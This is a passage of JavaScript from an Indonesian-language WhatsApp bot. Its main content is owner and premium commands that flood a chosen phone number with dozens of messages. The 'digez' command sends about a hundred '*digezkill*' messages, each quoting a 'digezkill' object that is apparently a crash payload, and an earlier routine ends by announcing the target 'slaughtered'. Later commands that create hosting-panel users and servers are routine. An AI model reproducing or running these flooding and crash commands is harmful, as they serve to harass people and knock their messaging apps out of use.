dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 8O%* '}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 9O%* '}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 100%* '}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*SELESAI* '}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 1O%* '}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 2O%*'}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 3O%*'}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 4O%*'}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 5O%*'}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 6O%* '}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 7O%* '}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 8O%* '}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 9O%* '}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 100%* '}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*SELESAI* '}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 1O%* '}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 2O%*'}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 3O%*'}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 4O%*'}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 5O%*'}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 6O%* '}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 7O%* '}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 8O%* '}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 9O%* '}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 100%* '}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*SELESAI* '}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 1O%* '}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 2O%*'}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 3O%*'}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 4O%*'}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 5O%*'}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 6O%* '}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 7O%* '}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 8O%* '}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 9O%* '}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 100%* '}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*SELESAI* '}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(from, {text: '*SUKSES TERBANTAI* ま'}, {quoted: m})
}
break
case 'digez' : {
if (!isPremium) return m.reply(`*khusus premium dan Owner*`)
Pe = m.mentionedJid[0] ? m.mentionedJid[0] : m.quoted ? m.quoted.sender : text.replace(/[^0-9]/g,'')+"@s.whatsapp.net"
dica.sendMessage(Pe, {text: '*digezkill*'}, {quoted:digezkill})
await sleep(1000)
dica.sendMessage(Pe, {text: '*digezkill*'}, {quoted:digezkill})
await sleep(1000)
dica.sendMessage(Pe, {text: '*digezkill*'}, {quoted:digezkill})
await sleep(1000)
dica.sendMessage(Pe, {text: '*digezkill*'}, {quoted:digezkill})
await sleep(1000)
dica.sendMessage(Pe, {text: '*digezkill*'}, {quoted:digezkill})
await sleep(1000)
dica.sendMessage(Pe, {text: '*digezkill*'}, {quoted:digezkill})
await sleep(1000)
dica.sendMessage(Pe, {text: '*digezkill*'}, {quoted:digezkill})
await sleep(1000)
dica.sendMessage(Pe, {text: '*digezkill*'}, {quoted:digezkill})
await sleep(1000)
dica.sendMessage(Pe, {text: '*digezkill*'}, {quoted:digezkill})
await sleep(1000)
dica.sendMessage(Pe, {text: '*digezkill*'}, {quoted:digezkill})
await sleep(1000)
dica.sendMessage(Pe, {text: '*digezkill*'}, {quoted:digezkill})
await sleep(1000)
dica.sendMessage(Pe, {text: '*digezkill*'}, {quoted:digezkill})
await sleep(1000)
dica.sendMessage(Pe, {text: '*digezkill*'}, {quoted:digezkill})
await sleep(1000)
dica.sendMessage(Pe, {text: '*digezkill*'}, {quoted:digezkill})
await sleep(1000)
dica.sendMessage(Pe, {text: '*digezkill*'}, {quoted:digezkill})
await sleep(1000)
dica.sendMessage(Pe, {text: '*digezkill*'}, {quoted:digezkill})
await sleep(1000)
dica.sendMessage(Pe, {text: '*digezkill*'}, {quoted:digezkill})
await sleep(1000)
dica.sendMessage(Pe, {text: '*digezkill*'}, {quoted:digezkill})
await sleep(1000)
dica.sendMessage(Pe, {text: '*digezkill*'}, {quoted:digezkill})
await sleep(1000)
dica.sendMessage(Pe, {text: '*digezkill*'}, {quoted:digezkill})
await sleep(1000)
dica.sendMessage(Pe, {text: '*digezkill*'}, {quoted:digezkill})
await sleep(1000)
dica.sendMessage(Pe, {text: '*digezkill*'}, {quoted:digezkill})
await sleep(1000)
dica.sendMessage(Pe, {text: '*digezkill*'}, {quoted:digezkill})
await sleep(1000)
dica.sendMessage(Pe, {text: '*digezkill*'}, {quoted:digezkill})
await sleep(1000)
dica.sendMessage(Pe, {text: '*digezkill*'}, {quoted:digezkill})
await sleep(1000)
dica.sendMessage(Pe, {text: '*digezkill*'}, {quoted:digezkill})
await sleep(1000)
dica.sendMessage(Pe, {text: '*digezkill*'}, {quoted:digezkill})
await sleep(1000)
dica.sendMessage(Pe, {text: '*digezkill*'}, {quoted:digezkill})
await sleep(1000)
dica.sendMessage(Pe, {text: '*digezkill*'}, {quoted:digezkill})
await sleep(1000)
dica.sendMessage(Pe, {text: '*digezkill*'}, {quoted:digezkill})
await sleep(1000)
dica.sendMessage(Pe, {text: '*digezkill*'}, {quoted:digezkill})
await sleep(1000)
dica.sendMessage(Pe, {text: '*digezkill*'}, {quoted:digezkill})
await sleep(1000)
dica.sendMessage(Pe, {text: '*digezkill*'}, {quoted:digezkill})
await sleep(1000)
dica.sendMessage(Pe, {text: '*digezkill*'}, {quoted:digezkill})
await sleep(1000)
dica.sendMessage(Pe, {text: '*digezkill*'}, {quoted:digezkill})
await sleep(1000)
dica.sendMessage(Pe, {text: '*digezkill*'}, {quoted:digezkill})
await sleep(1000)
dica.sendMessage(Pe, {text: '*digezkill*'}, {quoted:digezkill})
await sleep(1000)
dica.sendMessage(Pe, {text: '*digezkill*'}, {quoted:digezkill})
await sleep(1000)
dica.sendMessage(Pe, {text: '*digezkill*'}, {quoted:digezkill})
await sleep(1000)
dica.sendMessage(Pe, {text: '*digezkill*'}, {quoted:digezkill})
await sleep(1000)
dica.sendMessage(Pe, {text: '*digezkill*'}, {quoted:digezkill})
await sleep(1000)
dica.sendMessage(Pe, {text: '*digezkill*'}, {quoted:digezkill})
await sleep(1000)
dica.sendMessage(Pe, {text: '*digezkill*'}, {quoted:digezkill})
await sleep(1000)
dica.sendMessage(Pe, {text: '*digezkill*'}, {quoted:digezkill})
await sleep(1000)
dica.sendMessage(Pe, {text: '*digezkill*'}, {quoted:digezkill})
await sleep(1000)
dica.sendMessage(Pe, {text: '*digezkill*'}, {quoted:digezkill})
await sleep(1000)
dica.sendMessage(Pe, {text: '*digezkill*'}, {quoted:digezkill})
await sleep(1000)
dica.sendMessage(Pe, {text: '*digezkill*'}, {quoted:digezkill})
await sleep(1000)
dica.sendMessage(Pe, {text: '*digezkill*'}, {quoted:digezkill})
await sleep(1000)
dica.sendMessage(Pe, {text: '*digezkill*'}, {quoted:digezkill})
await sleep(1000)
dica.sendMessage(Pe, {text: '*digezkill*'}, {quoted:digezkill})
await sleep(1000)
dica.sendMessage(Pe, {text: '*digezkill*'}, {quoted:digezkill})
await sleep(1000)
dica.sendMessage(Pe, {text: '*digezkill*'}, {quoted:digezkill})
await sleep(1000)
dica.sendMessage(Pe, {text: '*digezkill*'}, {quoted:digezkill})
await sleep(1000)
dica.sendMessage(Pe, {text: '*digezkill*'}, {quoted:digezkill})
await sleep(1000)
dica.sendMessage(Pe, {text: '*digezkill*'}, {quoted:digezkill})
await sleep(1000)
dica.sendMessage(Pe, {text: '*digezkill*'}, {quoted:digezkill})
await sleep(1000)
dica.sendMessage(Pe, {text: '*digezkill*'}, {quoted:digezkill})
await sleep(1000)
dica.sendMessage(Pe, {text: '*digezkill*'}, {quoted:digezkill})
await sleep(1000)
dica.sendMessage(Pe, {text: '*digezkill*'}, {quoted:digezkill})
await sleep(1000)
dica.sendMessage(Pe, {text: '*digezkill*'}, {quoted:digezkill})
await sleep(1000)
dica.sendMessage(Pe, {text: '*digezkill*'}, {quoted:digezkill})
await sleep(1000)
dica.sendMessage(Pe, {text: '*digezkill*'}, {quoted:digezkill})
await sleep(1000)
dica.sendMessage(Pe, {text: '*digezkill*'}, {quoted:digezkill})
await sleep(1000)
dica.sendMessage(Pe, {text: '*digezkill*'}, {quoted:digezkill})
await sleep(1000)
dica.sendMessage(Pe, {text: '*digezkill*'}, {quoted:digezkill})
await sleep(1000)
dica.sendMessage(Pe, {text: '*digezkill*'}, {quoted:digezkill})
await sleep(1000)
dica.sendMessage(Pe, {text: '*digezkill*'}, {quoted:digezkill})
await sleep(1000)
dica.sendMessage(Pe, {text: '*digezkill*'}, {quoted:digezkill})
await sleep(1000)
dica.sendMessage(Pe, {text: '*digezkill*'}, {quoted:digezkill})
await sleep(1000)
dica.sendMessage(Pe, {text: '*digezkill*'}, {quoted:digezkill})
await sleep(1000)
dica.sendMessage(Pe, {text: '*digezkill*'}, {quoted:digezkill})
await sleep(1000)
dica.sendMessage(Pe, {text: '*digezkill*'}, {quoted:digezkill})
await sleep(1000)
dica.sendMessage(Pe, {text: '*digezkill*'}, {quoted:digezkill})
await sleep(1000)
dica.sendMessage(Pe, {text: '*digezkill*'}, {quoted:digezkill})
await sleep(1000)
dica.sendMessage(Pe, {text: '*digezkill*'}, {quoted:digezkill})
await sleep(1000)
dica.sendMessage(Pe, {text: '*digezkill*'}, {quoted:digezkill})
await sleep(1000)
dica.sendMessage(Pe, {text: '*digezkill*'}, {quoted:digezkill})
await sleep(1000)
dica.sendMessage(Pe, {text: '*digezkill*'}, {quoted:digezkill})
await sleep(1000)
dica.sendMessage(Pe, {text: '*digezkill*'}, {quoted:digezkill})
await sleep(1000)
dica.sendMessage(Pe, {text: '*digezkill*'}, {quoted:digezkill})
await sleep(1000)
dica.sendMessage(Pe, {text: '*digezkill*'}, {quoted:digezkill})
await sleep(1000)
dica.sendMessage(Pe, {text: '*digezkill*'}, {quoted:digezkill})
await sleep(1000)
dica.sendMessage(Pe, {text: '*digezkill*'}, {quoted:digezkill})
await sleep(1000)
dica.sendMessage(Pe, {text: '*digezkill*'}, {quoted:digezkill})
await sleep(1000)
dica.sendMessage(Pe, {text: '*digezkill*'}, {quoted:digezkill})
await sleep(1000)
dica.sendMessage(Pe, {text: '*digezkill*'}, {quoted:digezkill})
await sleep(1000)
dica.sendMessage(Pe, {text: '*digezkill*'}, {quoted:digezkill})
await sleep(1000)
dica.sendMessage(Pe, {text: '*digezkill*'}, {quoted:digezkill})
await sleep(1000)
dica.sendMessage(Pe, {text: '*digezkill*'}, {quoted:digezkill})
await sleep(1000)
dica.sendMessage(Pe, {text: '*digezkill*'}, {quoted:digezkill})
await sleep(1000)
dica.sendMessage(Pe, {text: '*digezkill*'}, {quoted:digezkill})
await sleep(1000)
dica.sendMessage(Pe, {text: '*digezkill*'}, {quoted:digezkill})
await sleep(1000)
dica.sendMessage(Pe, {text: '*digezkill*'}, {quoted:digezkill})
await sleep(1000)
dica.sendMessage(Pe, {text: '*digezkill*'}, {quoted:digezkill})
await sleep(1000)
dica.sendMessage(Pe, {text: '*digezkill*'}, {quoted:digezkill})
await sleep(1000)
dica.sendMessage(Pe, {text: '*digezkill*'}, {quoted:digezkill})
await sleep(1000)
dica.sendMessage(Pe, {text: '*digezkill*'}, {quoted:digezkill})
await sleep(1000)
dica.sendMessage(Pe, {text: '*digezkill*'}, {quoted:digezkill})
await sleep(1000)
dica.sendMessage(Pe, {text: '*digezkill*'}, {quoted:digezkill})
await sleep(1000)
dica.sendMessage(Pe, {text: '*digezkill*'}, {quoted:digezkill})
await sleep(1000)
dica.sendMessage(Pe, {text: '*digezkill*'}, {quoted:digezkill})
await sleep(1000)
dica.sendMessage(Pe, {text: '*digezkill*'}, {quoted:digezkill})
await sleep(1000)
dica.sendMessage(Pe, {text: '*digezkill*'}, {quoted:digezkill})
await sleep(1000)
dica.sendMessage(Pe, {text: '*digezkill*'}, {quoted:digezkill})
await sleep(1000)
dica.sendMessage(Pe, {text: '*digezkill*'}, {quoted:digezkill})
await sleep(1000)
dica.sendMessage(Pe, {text: '*digezkill*'}, {quoted:digezkill})
await sleep(1000)
dica.sendMessage(Pe, {text: '*digezkill*'}, {quoted:digezkill})
await sleep(1000)
dica.sendMessage(Pe, {text: '*digezkill*'}, {quoted:digezkill})
await sleep(1000)
dica.sendMessage(Pe, {text: '*digezkill*'}, {quoted:digezkill})
await sleep(1000)
dica.sendMessage(Pe, {text: '*digezkill*'}, {quoted:digezkill})
await sleep(1000)
dica.sendMessage(Pe, {text: '*digezkill*'}, {quoted:digezkill})
await sleep(1000)
dica.sendMessage(Pe, {text: '*digezkill*'}, {quoted:digezkill})
await sleep(1000)
dica.sendMessage(Pe, {text: '*digezkill*'}, {quoted:digezkill})
await sleep(1000)
}
break

case 'addusr': {
if (!itsMeDica) return m.reply(`*Khusus Owner Bot*`)

let t = text.split(',');
if (t.length < 1) return m.reply(`*Format salah!*
Penggunaan:
${prefix + command} user nomer`)
let username = t[0];
let u = m.quoted ? m.quoted.sender : t[1] ? t[1].replace(/[^0-9]/g, '') + '@s.whatsapp.net' : m.mentionedJid[0];
let name = username + "1-0gb"
let egg = "5"
let loc = "15"
let memo = "1-0"
let cpu = "1-0"
let disk = "1-0"
let email = username + "@g.com"
akunlo = "https://static.vecteezy.com/system/resources/previews/006/732/119/original/account-icon-sign-symbol-logo-design-free-vector.jpg" 
if (!u) return
let d = (await dica.onWhatsApp(u.split`@`[0]))[0] || {}
let password = Math.floor(Math.random() * 1e12).toString()
let f = await fetch(domain + "/api/application/users", {
"method": "POST",
"headers": {
"Accept": "application/json",
"Content-Type": "application/json",
"Authorization": "Bearer " + ptla
},
"body": JSON.stringify({
"email": email,
"username": username,
"first_name": username,
"last_name": username,
"language": "en",
"password": password
})
})
let data = await f.json();
if (data.errors) return m.reply(JSON.stringify(data.errors[0], null, 2));
let user = data.attributes
let f2 = await fetch(domain + "/api/application/nests/5/eggs/" + egg, {
"method": "GET",
"headers": {
"Accept": "application/json",
"Content-Type": "application/json",
"Authorization": "Bearer" + ptla
}
})
reply(`SUCCES CREATE USER ID: ${user.id}`)
ctf = `
┏━━━━━━━━━━━━━━━━━━⊱
┃Hai @${u.split`@`[0]}
┃Ini Adalah Data Akun Mu
┃JANGAN LUPA GANTI PASSWORD ACCOUNT
┣━━━━━━━━━━━━━━━━━━⬣
┃TUTORIAL GANTI PASSWORD AKUN : 
┃https://bit.ly/3ZBkHV6
┣━━━━━━━━━━━━━━━━━━⬣
┃⎙ [USER ID: ${user.id}]
┃⎙ USERNAME: ${user.username}
┃⎙ PASSWORD: ${password}
┃⎙ LOGIN: ${domain}
┣━━━━━━━━━━━━━━━━━━⬣
┃TUTORIAL PAKAI PANEL SILAHKAN CEK
┃https://bit.ly/3ZRFHHB
┗━━━━━━━━━━━━━━━━━━⬣
`
dica.sendMessage(u,{ text: ctf, mentions: [u] }, { quoted: m })
let p = await m.reply(`
┏━━━━━━━━━━━━━━━━━━⊱
┃*SUCCESSFULLY ADD USER *
┣━━━━━━━━━━━━━━━━━━⬣
┃TYPE: user
┣━━━━━━━━━━━━━━━━━━⬣
┃⎙ ID: ${user.id}
┃⎙ USERNAME: ${user.username}
┃⎙ EMAIL: ${user.email}
┃⎙ NAME: ${user.first_name} ${user.last_name}
┗━━━━━━━━━━━━━━━━━━⬣
`)

}
break
case 'addsrv': {
if (!itsMeDica) return reply('*Khusus Owner Bot*')
let s = text.split(',');
const today = new Date();
    today.setDate(today.getDate() + 30); 
    const tanggall = today.toLocaleDateString("ID", { timeZone: "Asia/Jakarta" });
if (s.length < 4) return m.reply(`*Format salah!*
Penggunaan:
${prefix + command} name,userId,cpu,memory`)
let u = m.quoted ? m.quoted.sender : t[1] ? t[1].replace(/[^0-9]/g, '') + '@s.whatsapp.net' : m.mentionedJid[0];
let name = s[0];
let desc = tanggall
let usr_id = s[1];
let egg = 15
let loc = 1
let memo_disk = s[3];
let cpu = s[2];

let f1 = await fetch(domain + "/api/application/nests/5/eggs/" + egg, {
"method": "GET",
"headers": {
"Accept": "application/json",
"Content-Type": "application/json",
"Authorization": "Bearer " + ptla
}
})
let data = await f1.json();
let startup_cmd = data.attributes.startup

let f = await fetch(domain + "/api/application/servers", {
"method": "POST",
"headers": {
"Accept": "application/json",
"Content-Type": "application/json",
"Authorization": "Bearer " + ptla,
},
"body": JSON.stringify({
"name": name,
"description": desc,
"user": usr_id,
"egg": parseInt(egg),
"docker_image": "ghcr.io/parkervcp/yolks:nodejs_18",
"startup": startup_cmd,
"environment": {
"INST": "npm",
"USER_UPLOAD": "0",
"AUTO_UPDATE": "0",
"CMD_RUN": "npm start"
},
"limits": {
"memory": memo_disk,
"swap": 0,
"disk": memo_disk,
"io": 500,
"cpu": cpu
},
"feature_limits": {
"databases": 5,
"backups": 5,
"allocations": 5
},
deploy: {
locations: [parseInt(loc)],
dedicated_ip: false,
port_range: [],
},
})
})
let res = await f.json()
if (res.errors) return m.reply(JSON.stringify(res.errors[0], null, 2))
let server = res.attributes
m.reply(`*SUCCESSFULLY ADD SERVER*

TYPE: ${res.object}

ID: ${server.id}
NAME: ${server.name}
MEMORY: ${server.limits.memory === 0 ? 'Unlimited' : server.limits.memory} MB
CPU: ${server.limits.cpu}%
CREATED AT: ${server.created_at}
EXPIRED: ${tanggall}`)
const obj = { 
                  id: u, 
                  expired: Date.now() + toMs('30d'), 
                 status: true 
                  }
    panel.push(obj)
    fs.writeFileSync('./db/panel/expired.json', JSON.stringify(panel, null, 2))
} 
break
// END
              
}
} catch (err) {
m.reply(util.format(err));
}
};

let file = require.resolve(__filename);
fs.watchFile(file, () => {
  fs.unwatchFile(file);
  console.log(chalk.redBright(`Update ${__filename}`));
  delete require.cache[file];
  require(file);
});
